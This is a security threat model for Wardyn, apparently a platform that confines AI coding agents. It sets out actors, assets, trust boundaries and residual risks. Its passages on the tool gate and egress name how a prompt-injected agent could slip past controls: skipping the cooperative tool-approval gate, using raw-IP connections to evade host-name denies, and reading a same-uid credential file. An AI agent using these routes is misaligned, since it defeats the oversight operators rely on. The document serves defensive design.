# Wardyn Published Threat Model

**Version:** v2 (tracks the shipped codebase; last reviewed at v0.12.1). Published alongside the codebase.

This document states what Wardyn defends, what it does not, and for each load-bearing control the bypass class that defeats it. Report a claim the code does not support under [SECURITY.md](../SECURITY.md).

---

## 0. Read this first

- **Scope.** Wardyn's own assets, trust boundaries and residuals. Shared terms, threat categories for agent systems and who owns each control are in [AGENT-THREAT-MODEL.md](AGENT-THREAT-MODEL.md).
- **Trusted.** The super admin, and wardynd with its database and key-encryption key, which hold the root secrets (asset 1). A runner host's own person is root there (B12); an organisation runner trusts its cluster's admins (B13).
- **Untrusted.** The agent and everything inside its sandbox (B1), dependencies and repository build content, outside network hosts, and a runner node after compromise ([§1](#1-actors)).
- **Where to look.** Boundaries in [§3](#3-trust-boundaries); residuals by area in [§5](#residuals-by-area); credentials that do enter a sandbox in [§5.1a](#51a-llm-egress-content-inspection--the-honest-claims-contract); [operator overrides](#operator-overrides-that-boot-past-a-fail-closed-gate) that boot past a fail-closed gate; the seven risks tracked first in [§6](#6-top-engineering-risks).
- **Status markers.** Controls are tagged **[shipped]** (sometimes dated or qualified, as `[v0.6 shipped]` or `[experimental]`) or **[planned]**. An untagged control is shipped, and an untagged claim the code does not enforce is a bug: report it.
- **Icons.** Status columns prefix (never replace) the word: 🟢 trusted / shipped / stable · 🟡 partially trusted / partial / planned · ⛔ untrusted / refused.

---

## 1. Actors

| Actor | Capability | Trust |
|---|---|---|
| **Honest developer** | Requests an agent run; reviews/merges PRs; owns the human `sub` in the delegation chain | 🟡 Trusted-but-accountable. Not granted the agent's runtime access. |
| **Prompt-injected agent (primary adversary)** | Arbitrary code execution inside its sandbox; reads any in-sandbox file; drives any tool the gateway exposes. Hostile payload arrives via repo content, web fetch, MCP tool output, dependency or issue text. | ⛔ **Untrusted.** This is the threat the whole platform exists to contain. |
| **Malicious insider (developer)** | Legitimately launches agent runs; uses the agent as laundering/cover for actions they could not perform under their own identity, or to dodge attribution. | 🟡 Authenticated, partially trusted, audited. |
| **Member on a member-mode desktop (topology m′)** | The human at the keyboard of an org-managed laptop where `WARDYN_USER_DESKTOP=true`: an OIDC session deriving `user`, so `isOperator` is false on every request. | 🟡 Authenticated, partially trusted, audited: [trust detail](#member-on-a-member-mode-desktop-topology-m). |
| | Onboards their OWN workspaces and mounts their OWN project directories into runs. Is **root on the laptop**, but is NOT the governance authority — config, policy and the admin credential are MDM/IdP-held. | |
| **Compromised dependency / supply chain** | Code executing with agent privileges inside the sandbox (build tooling, npm/pip postinstall, MCP server image). | ⛔ Untrusted; collapses into "prompt-injected agent" for containment purposes. |
| **Repo-supplied devcontainer/build content** | Arbitrary `Dockerfile` `RUN` / devcontainer feature / lifecycle-command execution during a workspace image build (`internal/envbuild`'s ENVBUILDER stage) — BEFORE any confinement tier exists. | ⛔ **Untrusted.** Executes on the host build container, not inside a Confinement Class and not behind `wardyn-proxy` — see residual #13 and boundary B8. |
| **External network attacker** | Hosts malicious endpoints; attempts domain fronting, DNS rebinding, confused-deputy against the egress/git proxy. | ⛔ Untrusted, off-box. |
| **Compromised single runner node** | Root on one runner host; tries lateral movement to control plane, other tenants' sandboxes, or the secret store. | ⛔ Untrusted after compromise; blast-radius containment target. |
| **Platform operator / SRE (super admin)** | Admin of the control plane (`admin`; `isOperator`). | 🟢 Trusted. Out of scope as an adversary in v1 (insider-admin threat = future hardening). |
| **Security admin (`security_admin`, v0.7)** | The second admin tier, beside the super admin: [what it governs and cannot reach](#security-admin-security_admin-v07). | 🟡 Trusted for governance; untrusted for run-reach, credential material and the host. The separation is real but partial — residual #14 states what it does and does not separate. |
| **Enrolled hybrid laptop (device, v0.8; deprecated in 0.9, removed in 1.0)** | Not a human — a member-mode laptop (topology m′) that has enrolled with an org control plane and holds a `wdd_`-prefixed device credential (issue #103). | 🟡 Authenticated, narrowly trusted, self-reporting. Trusted to submit ITS OWN audit rows under a chain the organisation verifies on ingest. |
| | `deviceAuth` ([`internal/api/devices_auth.go`](../internal/api/devices_auth.go)) resolves that bearer to a device identity ONLY, scoped ONLY to `/api/v1/devices/{id}/*` (push its own audit rows, heartbeat) — it is never a caller `isOperator` or `isMember` admits anywhere else. | Not trusted for completeness of what it chose to send, and not an operator or member principal on any other route. Residuals #50–#52 state the limits. |
| **Runner host (client mode, 0.9)** | A developer's laptop running `wardyn-runnerd`: it holds a runner key, dials out to the organisation and runs its owner's local runs. | 🟡 Authenticated by key possession; self-reporting, and its developer is root: [B12](#b12--runner-host-vs-the-organisation). |
| **Mac runner with macOS VM sandboxes (0.10, off by default)** | A company-managed Mac whose `wardyn-runnerd` also starts macOS guests under Apple's hypervisor; it is a runner host, so its person is root there. | 🟡 Authenticated by key possession; self-reporting; its guest is untrusted and bounded by the hypervisor: [B14](#b14--macos-vm-guest-vs-the-mac-that-runs-it). |
| **Organisation runner (Kubernetes, 0.9.3)** | `wardyn-runnerd` in a cluster, owned by the organisation rather than a person and claimed by a security operator; it runs any member's runs an organisation pool places on it. | 🟡 Authenticated by key possession; self-reporting; its cluster's admins are trusted with what its runs use: [B13](#b13--organisation-runner-vs-its-kubernetes-cluster). |

### Member on a member-mode desktop (topology m′)

- 🟡 Authenticated, partially trusted, audited.
- Distinct from "malicious insider": a DESKTOP-tier insider *is* the admin
  ([`docs/DESKTOP.md`](../docs/DESKTOP.md)).
- A member-mode developer deliberately is not — which makes the member-mount root allowlist a real
  boundary rather than a suggestion, with residual #26 its honest limit.

### Security admin (`security_admin`, v0.7)

- The SECOND admin tier — **beside** the super admin, not below it (`internal/auth/oidc`'s
  `RoleSecurityAdmin`; the `securityOps` router group, admitted by `isSecurityOperator`).
- Governs the deployment's security posture:
  - approval decisions of any kind on any run, audit read/export and chain verify,
  - capability-grant CRUD and the enforcement switches, governance profiles, session/token
    revocation, workspace egress writes,
  - and — through `ownsRunOrAdmin` — `POST /runs/{id}/kill` on a run they do not own.
- Deliberately CANNOT reach INTO a run: no attach ticket, no cookie attach lane, no take-over
  (`ownsRunOrSuperAdmin`), SSH keys stamped `user`, and no host-wide act such as
  `POST /api/v1/admin/sandboxes/sweep`.
- Capability-BOUNDED exactly like a member — `capAllowed`/`capGranted` exempt `isOperator` only, so
  no grant kind can widen this tier.

---

## 2. Assets (ranked by blast radius)

1. **Long-lived root secrets** — the GitHub App private key, model-provider API
   keys, the run-identity signing key, the internal CA key and the other keys of
   residual #49. Never in any sandbox.
   - Stored sealed in Postgres under a key-encryption key (derived from
     `WARDYN_AGE_KEY`, or a key service set by `WARDYN_KEK`), or in the
     organisation's Vault, OpenBao or Azure Key Vault.
   - In Postgres, whoever holds the key-encryption key and a copy of the database
     holds them all.
   - Cloud STS federation is not built: the broker refuses a `cloud_sts` grant
     (`ErrRequiresSPIRE`) under every identity provider, the experimental
     `spire` provider included, so no cloud STS credential is minted.
2. **The minting authority** — the broker's ability to issue scoped tokens.
   Compromising the minting decision path is worse than stealing one minted
   token.
3. **Minted short-lived credentials** — 1h repo-scoped GitHub installation
   tokens and OAuth-exchange tokens (a `cloud_sts` grant mints nothing, asset 1). Bounded by TTL,
   scope and audience.
4. **Source code + the git push capability.**
   - The git lane's minted GitHub installation token is repo-scoped and permission-clamped (max
     `contents:write` + `pull_requests:write`, 1h TTL).
     - A GitHub CLI grant's token carries its capabilities, within the App's installation
       permissions.
   - Bot-branch-namespace confinement (`wardyn/<run-id>/*`) is **[shipped, default-on]** at the
     git-broker proxy route: it parses the `git-receive-pack` pkt-line command section and refuses
     every ref outside `refs/heads/wardyn/<run-id>/` (including deletes) before minting.
   - No opt-in is needed: `agent-run` checks each cloned repo out onto
     `wardyn/<run-id>/work`; `WARDYN_GIT_BROKER_ENFORCE_BRANCH_NS=false` is the escape hatch.
   - Dispatch also subtracts and denies the broker-managed GitHub hosts — `github.com`,
     `api.github.com`, `codeload.github.com`, `*.githubusercontent.com`, plus that forge's
     `ssh.<forge>` SSH-over-443 endpoint — so the brokered route is the only route to those host
     NAMES.
   - `wardyn-git-helper` mints no installation token into a brokered sandbox.
   - It is a NAME deny: the verdict keys on the requested host string, so a raw-IP
     `CONNECT` is a different key, which `allow_all_egress` would permit (measured).
   - See [`docs/POLICIES.md`](../docs/POLICIES.md).

   **The parser binds the brokered App lane by default and the `git_pat` lane on
   request, and on the SAME forge no second lane is left beside it.**

   - An `ssh_key` push is not smart-HTTP, so no receive-pack parser can bind it. A `git_pat` push
     is a different case.
     - The never-resident git_pat lane (default ON) removes the tunnel by design — `pat_broker.go`
       terminates the sandbox's request on the proxy's own cleartext route and `validGitRest` admits
       `POST git-receive-pack` there —
     - so a parser COULD bind it, and whether it does is a scoping DECISION rather than an
       impossibility.
   - 0.7.2 takes that decision and wires the SAME parser (`confinePush`, one step both brokers call,
     reusing the `brokered:git:branch-ns*` rule sources)
     - to the git_pat lane behind the pat scope of `WARDYN_GIT_BROKER_ENFORCE_BRANCH_NS` (folded by
       #203 from the standalone `WARDYN_GIT_PAT_BROKER_ENFORCE_BRANCH_NS`), **default off** —
     - the opposite default from the App lane, because a PAT carries whatever scope the operator
       issued and Wardyn cannot narrow it,
     - so the namespace there is a convention imposed on a credential Wardyn does not bound, over
       forges whose push-ref conventions are not GitHub's.
   - An operator who wants it says so; nothing pushes differently until they do
     (`PATBranchNSEnforced` in
     [`internal/egress/proxy/git_broker.go`](../internal/egress/proxy/git_broker.go) states the
     same reasoning beside the code, and [`docs/ENV.md`](../docs/ENV.md) carries the row).
   - Either way it is not a second lane on a brokered forge: for a forge a run IS brokered for,
     `api.validateGrantLaneExclusivity` refuses a policy declaring a `github_token` grant alongside
     an `ssh_key` **or** `git_pat` grant for it.
   - And dispatch's `api.dropBrokeredGrants` withholds any already-stored `ssh_key` **or** `git_pat`
     grant from the sandbox env (audited `run.ssh.drop`) on top of denying the endpoint — the key
     is never resident, not merely unreachable.
   - With the PAT broker on, the proxy also refuses a raw mint of every `git_pat` grant id of the
     run (`isBrokeredPATGrant`, `brokered:mint`).
   - The set is every `git_pat` row, since a shadowed, vetoed or withheld grant is absent from the
     per-host allowlist yet still mintable by id, and a revive recomputes it so a pre-upgrade run
     is covered.
   - (This reverses an earlier decision recorded in the same review; `confineGitBrokerEgress`,
     [`internal/api/runs_dispatch_gitbroker.go`](../internal/api/runs_dispatch_gitbroker.go), says
     why deliberately.)
   - An **unbrokered** SSH credential — an `ssh_key` for a forge holding no `github_token` (a GitLab
     host, or `github.com` with no repos granted) — signs in through the run proxy's SSH agent
     and is not resident; §5.1a states its bounds.
   - A token exfiltrated from the proxy itself is bounded only by whatever
     GitHub-side ruleset the operator created.
     - `VerifyRefRuleset` ([`internal/broker/ruleset.go`](../internal/broker/ruleset.go)) reads it
       back — `creation`, `update` and `deletion` in force outside the run namespace, neither in
       force inside it, every backing ruleset's `current_user_can_bypass` equal to `"never"` —
     - it is a sampled check (three outside names, at one, two and three components, plus one inside name), not a proof over every pattern,
     - the setup checklist grades it (never `fail`, only `warn`/unknown),
     - and `WARDYN_GITHUB_REQUIRE_REF_RULESET` (opt-in, default off) turns the same read into a
       pre-mint gate.
   - Branches only: the ruleset leaves `refs/tags/*` open, and classic branch protection (a
     different API) does not surface in the rules endpoint this reads, so a repo protected that way
     still grades unconfined.

   **Push content, not only push location, since 0.8.**

   - Branch-namespace confinement bounds WHERE a push lands; it says nothing about WHAT the push
     changes there.
   - `push_rules` (`deny_paths`, `max_inspect_pack_mib`) closes that gap on both brokered lanes —
     `github_token` and `git_pat` alike, read independently of either lane's branch-namespace switch
     —
     - by buffering the receive-pack request up to an inspection ceiling and refusing a push that
       introduces a denied path, is too large to inspect, or cannot be read from its own bytes
     - ([`internal/egress/proxy/push_rules.go`](../internal/egress/proxy/push_rules.go); rule
       sources `brokered:git:push-rules`, `brokered:git:push-too-large`,
       `brokered:git:push-uninspectable`; see [`docs/POLICIES.md`](../docs/POLICIES.md)).
   - No new invariant: this is invariant 5, "fail closed; never overclaim"
     ([`ARCHITECTURE.md`](../ARCHITECTURE.md)), applied to a request the broker cannot fully read —
     - an uninspectable push is refused rather than forwarded on the assumption it is clean.
     - And it keeps the broker's own "no widening" and "fail closed" invariants
       ([`internal/broker/broker.go`](../internal/broker/broker.go)) intact by adding a proxy-side
       gate ahead of forwarding rather than changing what is minted.
   - It decides what reaches the forge, not whether a credential is issued, because the push's own
     discovery request has already minted it.
   - Same structural bound as branch-namespace confinement: unenforceable on an `ssh_key` push (no
     receive-pack parser sits on git's SSH transport), and enforced on `git_pat` regardless of the
     pat scope of `WARDYN_GIT_BROKER_ENFORCE_BRANCH_NS`.
   - That scope is WHERE-only and never gates WHAT a `git_pat` push may touch.

5. **Audit integrity** — the append-only control-plane log, eBPF ground truth,
   PTY recordings.
   - Tampering defeats incident response.
   - Append-only protects what IS written; it does not yet guarantee every control-plane action
     produces an event, and PTY recordings are tamper-EVIDENT, not tamper-proof
     ([§4](#4-in-scope-defenses) "Audit tampering by in-sandbox actor").
   - Control-plane audit writes (identity mint/revoke, approval decide, broker mint/revoke) are
     still best-effort AT THE CALL SITE (fire-and-forget, not wrapped in the mint transaction).
   - But the shared recorder chain (`maskingRecorder -> spoolingRecorder -> auditRec`, shared by
     API, broker, identity, approvals and sweeper) spools a failed primary Postgres write to a
     durable local append-only JSONL fallback (`WARDYN_AUDIT_SPOOL`) instead of silently dropping
     it.
   - That is durability via a local fallback, not a transactional guarantee — a write and its
     spool append can still both fail (logged loudly); see [`ARCHITECTURE.md`](../ARCHITECTURE.md)
     invariant 6.
   - The ground-truth ingest path ([§4](#4-in-scope-defenses)) is already fail-closed.
6. **Tenant isolation** — one tenant's sandbox must not reach another's
   workload, secrets or network.
7. **The delegation chain** (`sub=human`, `act=agent-run-SPIFFE-ID`) —
   attribution integrity; target of the IETF delegation-chain-splicing attack
   class (March 2026).
8. **The authorization source itself — `role_mappings` and `governance_units`**
   (migrations `0051_role_mappings.sql`, `0052_governance_profiles.sql`,
   `0053_role_mappings_security_admin.sql`).
   - Ranked LAST by immediacy and near the top by consequence: since v0.7 the role a session
     derives is not only env-authored (`WARDYN_OIDC_ROLE_MAP`) but DB-resident and
     console-writable, and `0053` widened `role_mappings.role` to accept `security_admin`.
   - A write there mints an admin tier at the subject's NEXT LOGIN — no restart, no config change,
     nothing in the process's own environment to review.
   - That is why the writing authority is the narrower one: all four `/access` routes are
     `operatorOnly` (super admin), never `securityOps`, so the second tier cannot promote itself or
     anyone else.
   - Bounded by attribution, not prevention (`access.role_mapping.write`/`.delete`), and by
     `validDefaultRole` (`cmd/wardynd`) refusing `security_admin` as `WARDYN_OIDC_DEFAULT_ROLE` — a
     fallthrough tier is exactly the accident that must never grant it.

---

## 3. Trust Boundaries

| Boundary | Status | Description |
|---|---|---|
| **B1 — Sandbox vs. everything else** | 🟢 shipped | The hard boundary; the agent runs on the untrusted side. Enforced by isolation tier (runc-hardened / gVisor / Kata), the VM boundary of B14 and B15, and L0 structural network confinement. Every higher-layer control assumes the agent is hostile here. |
| **B2 — Sandbox vs. egress proxy** | 🟢 shipped | Sole network path out is the wardyn-proxy sidecar, default-deny. `HTTP_PROXY`/`HTTPS_PROXY` are set for compatibility; the env-var-bypass class is defended structurally at L0 (no route off the host, so nothing to bypass to), not by omitting the var. |
| **B3 — Sandbox vs. MCP/tool gateway** | 🟡 **partial (L3)** | The in-sandbox per-tool-call decision plane is cooperative; the proxy enforces `deny` and `approve_each` on remote MCP servers attached through it, and does not mediate other tools: [detail](#b3--sandbox-vs-mcptool-gateway). |
| **B4 — Agent-run identity vs. token broker** | 🟢 shipped | A per-run JWT: wardynd's embedded issuer by default (SPIFFE-shaped; the runner asserts the attestation), or a SPIRE JWT-SVID under the experimental, Kubernetes-only `spire` provider. The broker is the only thing that can turn an identity and an approval into a credential. |
| **B5 — Approval gate vs. credential issuance** | 🟢 shipped | Coupling: a high-risk action's approval is what mints the scoped token. Threat-modeled in section 4. |
| **B6 — Runner data plane vs. control plane** | 🟡 partial | TLS with a pinned CA and a per-run bearer; the run's certificate too when WARDYN_INTERNAL_MTLS is on: [detail](#b6--runner-data-plane-vs-control-plane). |
| **B7 — Control plane vs. SIEM/customer** | 🟢 shipped | Outbound-only export (syslog, webhook, file, OTLP); no inbound trust. |
| **B8 — Untrusted build container vs. host daemon + registry** | 🟢 shipped | The image build runs on the host daemon before any confinement tier: [detail](#b8--untrusted-build-container-vs-host-daemon--registry). |
| **B9 — SSH gateway pre-auth listener vs. everything else** | 🟢 **[v0.5+ shipped]** | Off in the daemon by default, on in the one-line installer and the desktop envelope: [detail](#b9--ssh-gateway-pre-auth-listener-vs-everything-else). |
| **B10 — UI-sandbox gateway origin vs. the console origin** | 🟢 **[v0.6 shipped]** | A second HTTP listener (`WARDYN_UI_SANDBOX_LISTEN`, off by default — no var set, no listener, not even a relay cookie key generated) relaying one policy-declared sandbox loopback port to a browser ([`docs/UI-SANDBOXES.md`](../docs/UI-SANDBOXES.md)). |
| | | What crosses is **content authored inside B1** — the relayed app's own HTML/JS executing in the operator's browser — so this is a BROWSER-ORIGIN boundary and the separate origin is the enforcement. |
| | | Boot refuses a listen address equal to `-listen`, because on the console's origin that sandbox-authored code could read the console's token storage (see "Console auth token storage") and drive every admin action. |
| | | Like B9 the bytes ride the SAME `Runner.ExecStream` + `socat` lane the SSH `-L` forward uses, inside the existing sandbox netns — no pod/container-IP dial, no NetworkPolicy delta. |
| **B11 — Governance authority vs. the authorization source** | 🟢 **[v0.7 shipped]** | The boundary between the tier that GOVERNS a deployment and the tier that decides who holds a tier at all. |
| | | v0.7 splits admin in two (`isOperator` = super only, `isSecurityOperator` = super OR `security_admin`) and moves the role map into the database (asset #8), so "who is an admin" became a console-writable row. |
| | | The boundary is the router split: every `/access` route — the one write path into `role_mappings` — is `operatorOnly`, while the governance surfaces the second tier owns are `securityOps`. |
| | | A security admin therefore governs the posture and cannot promote anyone, including themselves. |
| | | The two tiers sit BESIDE each other rather than nested, which is why `security_admin` never satisfies a check that means "reaches into a run it does not own" (SSH-key role stamps, attach tickets, take-over). |
| | | Refusals on each side audit distinctly (`authz.denied` `reason` `admin_surface` vs `security_admin_surface`) so a reader can tell WHICH tier a denial was measured against. Residual #14. |
| **B12 — Runner host vs. the organisation** | 🟡 partial **[0.9]** | A developer-administered laptop runs what the organisation schedules, enforces and audits: [detail](#b12--runner-host-vs-the-organisation). |
| **B13 — Organisation runner vs. its Kubernetes cluster** | 🟡 partial **[0.9.3]** | An organisation's runner in a cluster: outbound-only, ServiceAccount and NetworkPolicy isolation, and the cluster's admins trusted: [detail](#b13--organisation-runner-vs-its-kubernetes-cluster). |
| **B14 — macOS VM guest vs. the Mac that runs it** | 🟡 partial **[0.10]** | A macOS guest under Apple's hypervisor on a company-managed Mac: one NIC to the run's own proxy, a managed-Mac gate that is two assertions, and a ledger any local account can starve: [detail](#b14--macos-vm-guest-vs-the-mac-that-runs-it). |
| **B15 — Linux VM guest vs. the runner host** | 🟡 partial **[0.10]** | A Linux guest under QEMU/KVM in the run's unprivileged agent container (Docker), or the run's pod under the `CC3` RuntimeClass (Kubernetes): [detail](#b15--linux-vm-guest-vs-the-runner-host). |
| **B16 — An organization's identity provider vs. a service identity** | 🟡 partial | Off by default. A signed-in admin's trust, held for a second admin under four-eyes, maps one exact issuer, audience and subject to one service identity. RS256 only; a swapped token lives at most an hour: [detail](../docs/operations/inbound-federation.md). Residual #100. |

A sandbox's reach is set by the run's policy and grants, and Wardyn's own limit layers only narrow it. It is not always bounded by what the operating person's own accounts can reach: a credential an organisation component supplies (a `shared` secret) is read from the operator's store and delivered whoever owns the run, by design. The limit layers are: the Wardyn boundary, the deployment and unit ceilings, restrictions, the run's policy, the person's walls and the run's wall preset.

<picture><source media="(prefers-color-scheme: dark)" srcset="../docs/img/nested-limits-dark.svg"><img src="../docs/img/nested-limits.svg" alt="Nested limits, outermost first: the Wardyn boundary, deployment and unit profiles, restrictions, the run's policy, your walls and the wall preset, each only narrowing."></picture>

A run gets what every layer allows. The run's policy record names the layer that decided each value; the layer names and their order are in [how it narrows](../docs/operations/boundary.md#how-it-narrows).

### B3 — Sandbox vs. MCP/tool gateway

- Separate enforcement plane from B2 — a prior agent egress firewall was blind to MCP traffic, so
  tool egress is a first-class boundary.
- **Shipped half (v0.7):** a per-tool-call DECISION plane.
  - `cmd/wardyn-toolgate` — an in-sandbox stdio MCP relay built into the agent images — is wired as
    claude's `--permission-prompt-tool` on a run dispatched with `tool_approvals=hold`.
  - It raises each call through the proxy's brokered `POST /wardyn/v1/approvals`, and the run's
    OPERATOR-authored `tool_rules` are resolved PROXY-SIDE (`decideByToolRules`, outside the
    sandbox, on the policy the control plane resolved).
  - `allow`/`deny` answer immediately with no human, `hold` raises the approval, and all three
    write a decision-log row.
- **Bypass class, and it is the whole boundary question:** the gate is IN-SANDBOX and COOPERATIVE.
  - An agent that does not call it is not gated, the harness auto-approves its own read-only-safe
    command class without consulting it, and it covers one harness.
  - A decision plane, not a containment one.
  - Note also that `ToolAllow` is WIDENING authority evaluated outside the sandbox: an operator
    writing `tool_rules` is pre-approving calls no human will see.
- **Shipped half, for attached remote MCP servers:** the proxy's MCP broker enforces outside the sandbox.
  - A server is attached through the proxy only. Its host is refused on the ordinary route above every
    allow, so a direct request to it is denied.
  - Before forwarding, the broker refuses a `tools/call` the run's rules `deny` and holds an
    `approve_each` call for a person's yes on that call's exact arguments. A caller that skips the
    harness and the in-sandbox relay is still bound by both.
  - A `hold` is not asked there: it passes, because the harness or the relay asked before the call, so a
    direct call that skips both is not held.
- **What the proxy does not mediate:** a tool that is not a remote MCP server attached through the
  proxy (an MCP server running in the sandbox, a local tool, or any other egress to an allowed host) has
  only the cooperative gate above and the egress policy of B2. This is not a claim that every tool call
  is mediated.
- **Above this plane (0.8):** a governance profile's autonomy rubric decides, control-plane side and
  before dispatch, whether a run may operate at `L2`/`L3` (auto-approval, seeded auto tools,
  `task_mode=exec`) at all, graded on the run's posture.
  - It is a gate on WHETHER the cooperative in-sandbox relay above is ever bypassed by policy, not a
    replacement for it, and does not change this boundary's bypass class.
  - A run correctly resolved to an unattended level still depends on the same in-sandbox,
    cooperative `tool_rules`/`wardyn-toolgate` decision plane once it launches.
- **Per-harness rules (0.9), same-uid residual:** with two or more harnesses, only the harness Wardyn
  starts holds the tool-approval credential that selects its own rules. It is a file at
  `/run/wardyn/secrets/wardyn-toolgate-<harness>` read into that harness's process environment only.
  - Docker: mode 0400, owned by the agent uid. Kubernetes (0.10.0): copied by an init container running as the agent uid into a memory-backed volume at mode 0400, owned by that uid; the Secret volume is not mounted in the agent's containers, and a `file_secret` or component file is deleted after its first read (`agentSecretVolumes` in [`internal/runner/k8s/agent_secrets.go`](../internal/runner/k8s/agent_secrets.go))
    through the pod's fsGroup 1000, and the plaintext also sits in the run's Secret object. On krun
    the guest runs as root, so the mode bounds nothing.
  - Readers: any process running as uid 1000 in the sandbox, attach and exec shells included (the
    file or `/proc/<pid>/environ`), and every process the harness starts. Such a process can send
    the credential and be decided by the started harness's rules. Accepted: the tool gate is
    cooperative, so a uid boundary around the credential would not stop a process that skips the gate.
- **A harness started by hand (0.9)** holds no credential. Its calls are decided as calls from no harness, by the strictest of the run's rule sets (`strictestToolEffect`), so it never borrows the started harness's looser rules.
- **Posture routing (0.9):** a background Claude Code run whose resolved policy holds or denies a tool, or whose launcher set a tool rule or default, is routed through this gate.
  - The routed lane is never looser than the ungated run it replaces: tools nobody names keep running unless the policy's own `*` rule holds or denies them, and a run already on the gated lane keeps its hold default.
  - A person's rule is combined with the policy's as the stricter of the two for each tool; it is never an exception to the policy.

### B6 — Runner data plane vs. control plane

- **Transport: TLS with a pinned CA [v0.7.12 shipped].**
  - Every proxy→control-plane call — the credential resolve
    (`GET /api/v1/internal/injection/{grant}`, the one API that returns a secret VALUE), mints,
    token renewal, decisions, approvals, uploads — rides wardynd's proxy-facing TLS listener
    (`WARDYN_INTERNAL_LISTEN`).
  - And the proxy trusts only wardynd's own internal CA for it
    - (`internal/hoptls`: minted on first boot into the secret store as `wardyn-internal-ca`, handed
      to each proxy in its sealed config; never the system roots, never `WARDYN_TRUSTED_CA_FILE`).
  - `http://` is refused at wardynd boot and at proxy start unless the URL's host is loopback
    (`hoptls.CheckURL`).
- **Authentication: bearer, plus the run's certificate when switched on.**
  - A per-run token (minted by the identity provider, verified via `internalAuth`) authenticates the proxy on every
    request; the bearer and the denylist are checked whatever certificate is shown.
  - With `WARDYN_INTERNAL_MTLS=true` (off by default; the `spire` identity provider and the Kubernetes runner only),
    the proxy also presents its run's X.509-SVID, and a request that did not come through a runner's relay is refused
    unless that certificate verifies against the SPIRE bundle and names the same run as the token.
  - A certificate is not revoked at the kill; it lasts until it expires, and the denied token is what stops the run.
  - With the switch on, a run on an organization pool's remote-hosted runner is refused (`internal_peer_required`) at
    its proxy's first control-plane call, because that proxy has no run certificate: leave the switch off there.
  - So the pinned CA authenticates the server to the proxy, and the bearer the proxy to the server.
- `wardyn-tetragon-ingest` rides the same listener under the same rule [0.8]:
  - its audit-write-only bearer (`aud=wardyn-groundtruth`) goes to `https://wardynd:8443`, pinned to
    the internal CA, whose public certificate wardynd publishes beside
    `WARDYN_GROUNDTRUTH_TOKEN_FILE`.
  - The ingest refuses a non-loopback `http://` URL and an `https://` URL with no CA file
    (`controlPlaneClient`).
- The chart grants the runs namespace the internal port only, never `http`.
- Whenever the internal listener runs, the console listener refuses `/api/v1/internal/*` with a 404
  (`api.Server.Handler`) [0.8],
  - so the pinned hop is the only way in and a bearer sent to the console is never honoured.
- **Residuals:** no current-version component sends a bearer to wardynd in plaintext on a
  non-loopback install.
  - A caller misconfigured onto the console listener (or a pre-0.7.12 compose run still in flight
    after an upgrade) still puts its bearer on that wire before the 404; it is refused, not
    prevented.
  - A loopback-only local install has no internal listener and serves the surface on the console.
  - Whoever can read wardynd's secret store with its age key holds the CA key, the same custody as
    the signing key.
  - A compromised runner is assumed; the control plane never trusts runner-asserted identity claims.
- **Relayed hops [0.9, client mode]** ([design §4.3](../docs/design/0.9/PLAN.md#43-runner_id-binding-in-internalauth)).
  - A runner forwards a laptop proxy's TLS to `ControlPlaneURL` byte for byte, so TLS ends at wardynd and no CA key is on the laptop.
  - The relay listener serves only `relayedInternalRoutes`; `/internal/groundtruth`, scan results and the container-login upload are refused there (`relay_route_refused`). Injection and mint through a relay serve only a grant delivered `own` (`refuseRelayedDelivery`).
  - `internalAuth` refuses a relayed request for a run not placed on that runner (`relay_runner_mismatch`) and an unrelayed one for a local run (`relay_required`) (`refuseRelayBinding`, [`internal/api/internal_relay.go`](../internal/api/internal_relay.go)). Residual #71.
  - **On an organisation runner [0.9.3]** the proxy pod's host alias resolves the organisation's control-plane name to the relay Service address, so that name reaches the organisation only through the relay (`ControlPlaneRelay` in [`internal/runner/k8s/sandbox_runner_pod.go`](../internal/runner/k8s/sandbox_runner_pod.go)).
    - The relay accepts a connection only from the address of one of the runner's live, unfenced proxy pods, and closes a fenced run's connections (`k8sRelay`, [`cmd/wardyn-runnerd/relay_k8s.go`](../cmd/wardyn-runnerd/relay_k8s.go)). TLS still ends at wardynd, and the run-token and `runner_id` binding above apply unchanged.
- **Organisation credentials used by a self-hosted run (`via_org`) [0.9].**
  - A `via_org` credential is used by the developer's run but never read: the value stays at the
    organisation, which re-runs the run's egress checks as authoritative and dials the destination over
    its own TLS.
  - The organisation serves this only through the run's own runner relay with the run token, for this
    run's `via_org` grants, to each grant's host on 443, within 16 streams, 8 GiB a run per server
    replica (reset on restart; headers are not counted; each open stream can pass the total by about one chunk each way) and 10 minutes idle.
  - **Residual:** the laptop proxy terminates the sandbox's TLS to forward these requests, so the
    developer (root on the laptop) sees each request and response in plaintext and can make any request
    the rule's pins and the policy allow while the run lives (residual #75).
  - **Azure DevOps minted tokens [0.10.1].** A minted token is also a `via_org` class, when the connection's
    `runner_via_org` is on and the policy sends it `via_org`. The token stays at the organisation, which serves it
    only on hosts the run's gate covers. `/wardyn/git/` is tied to the Azure DevOps grant by the host in the
    path, never the request's authority, and `/wardyn/gh/` to a GitHub grant.

### B8 — Untrusted build container vs. host daemon + registry

- The devcontainer build / BYOI wrap (`internal/envbuild`) runs on the HOST Docker daemon, before
  any confinement tier exists.
- Capped (CapDrop ALL, resource limits) but not sandboxed by a Confinement Class and not behind
  `wardyn-proxy`.
- Reaches only `WARDYN_ENVBUILD_BUILD_NETWORK`:
  - compose default: the dedicated `${WARDYN_NS:-wardyn}-envbuild` bridge
    (`WARDYN_ENVBUILD_BUILD_NETWORK` in
    [`deploy/compose/docker-compose.yaml`](../deploy/compose/docker-compose.yaml));
  - bare-binary and host mode default to `none` (`effectiveBuildNetwork`,
    [`internal/envbuild/builder.go`](../internal/envbuild/builder.go));
  - never `host`, which stays a warned-against override.
- Plus the layer-cache registry, which is multi-homed and unauthenticated (the `registry` service in
  [`deploy/compose/docker-compose.yaml`](../deploy/compose/docker-compose.yaml)).
- **Build record (0.9).** A workspace build records its inputs and the image it made. A rebuild reproduces the pinned base, features and claude-code version. When a pinned input is gone it fails naming that input.
  - This pins inputs, not bytes: feature scripts and package managers float, so a rebuilt image has a new id. A build that could not be pinned is recorded as not reproducible.
- Residual #13.

### B9 — SSH gateway pre-auth listener vs. everything else

- An anonymous-until-authenticated TCP listener (`WARDYN_SSH_LISTEN`).
- The DAEMON default is off — no var set, no listener, no host key generated — but **two shipped
  deployments turn it on for every install**:
  - the one-line installer writes `WARDYN_SSH_LISTEN=:2222` into every `.env` it creates *and
    backfills it on upgrade*,
  - and the desktop envelope ships it on.
- So this boundary is live on every managed laptop and every `curl … | sh` box, bound to loopback by
  the compose host-port publish (`127.0.0.1:2222`) rather than left unexposed.
- With the listener off, a run's owner still has an unmasked, unrecorded command door: REST exec
